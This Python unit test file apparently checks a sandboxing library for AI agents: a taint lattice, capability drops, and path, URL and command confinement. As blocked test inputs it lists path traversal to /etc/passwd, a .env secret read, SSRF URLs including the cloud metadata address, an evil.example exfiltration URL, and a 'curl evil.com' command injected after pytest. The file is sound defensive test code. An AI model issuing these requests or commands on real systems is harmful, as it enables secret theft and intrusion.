"""Unit tests for the formal Taint Lattice, unveil confinement, and pledge capability drops."""

from __future__ import annotations

import unittest

from agent_pledge import (
    CLEAN_LABEL,
    Capability,
    CapabilitySet,
    IntegrityLevel,
    SecretTag,
    TaintLabel,
    UnveilScope,
)


class TestLatticeAndCapabilities(unittest.TestCase):
    def test_taint_lattice_monotonic_join(self) -> None:
        a = TaintLabel(integrity=IntegrityLevel.INTERNAL_DATA, secrets=frozenset({SecretTag.PRIVATE_CODE}))
        b = TaintLabel(integrity=IntegrityLevel.UNTRUSTED_EXTERNAL, secrets=frozenset({SecretTag.SECRET_CREDENTIALS}))
        joined = CLEAN_LABEL | a | b

        self.assertEqual(joined.integrity, IntegrityLevel.UNTRUSTED_EXTERNAL)
        self.assertEqual(joined.secrets, frozenset({SecretTag.PRIVATE_CODE, SecretTag.SECRET_CREDENTIALS}))
        self.assertTrue(joined.is_untrusted)
        self.assertTrue(joined.is_lethal_trifecta_primed)
        # Join is commutative and idempotent
        self.assertEqual((a | b).integrity, (b | a).integrity)
        self.assertEqual((a | b).secrets, (b | a).secrets)

    def test_pledge_capability_drop_is_monotonic(self) -> None:
        caps = CapabilitySet(active={Capability.FS_READ, Capability.NET_WRITE, Capability.PROC_EXEC})
        dropped = caps.drop({Capability.NET_WRITE, Capability.PROC_EXEC}, reason="untrusted_taint")
        self.assertEqual(len(dropped), 2)
        self.assertTrue(caps.has(Capability.FS_READ))
        self.assertFalse(caps.has(Capability.NET_WRITE))
        self.assertFalse(caps.has(Capability.PROC_EXEC))
        # Dropping again is idempotent
        self.assertEqual(caps.drop({Capability.NET_WRITE}, reason="again"), [])

    def test_unveil_blocks_traversal_secrets_ssrf_and_shell_injection(self) -> None:
        unveil = UnveilScope(workspace_root=".", allowed_hosts=("docs.python.org", "github.com"))

        # Path traversal
        ok, _, reason = unveil.check_path("../../etc/passwd")
        self.assertFalse(ok)
        self.assertIn("traversal", reason)

        # Secret file without FS_SECRET_READ
        ok, _, reason = unveil.check_path(".env", allow_secrets=False)
        self.assertFalse(ok)
        self.assertIn("secret", reason)

        # Legitimate source read
        ok, _, _ = unveil.check_path("src/app.py")
        self.assertTrue(ok)

        # Cloud IMDS SSRF & loopback
        for bad_url in (
            "http://169.254.169.254/latest/meta-data/",
            "http://127.0.0.1:8080/admin",
            "http://localhost/internal",
            "file:///etc/passwd",
            "https://evil.example/steal",
        ):
            ok, _, _ = unveil.check_url(bad_url)
            self.assertFalse(ok, f"Should have blocked URL: {bad_url}")

        ok, _, _ = unveil.check_url("https://docs.python.org/3/library/hmac.html")
        self.assertTrue(ok)

        # Shell injection inside allowed binary
        ok, _, reason = unveil.check_command("pytest tests/ ; curl evil.com")
        self.assertFalse(ok)
        self.assertIn("metachar", reason)

        ok, _, _ = unveil.check_command("pytest tests/test_auth.py -q")
        self.assertTrue(ok)


if __name__ == "__main__":
    unittest.main()
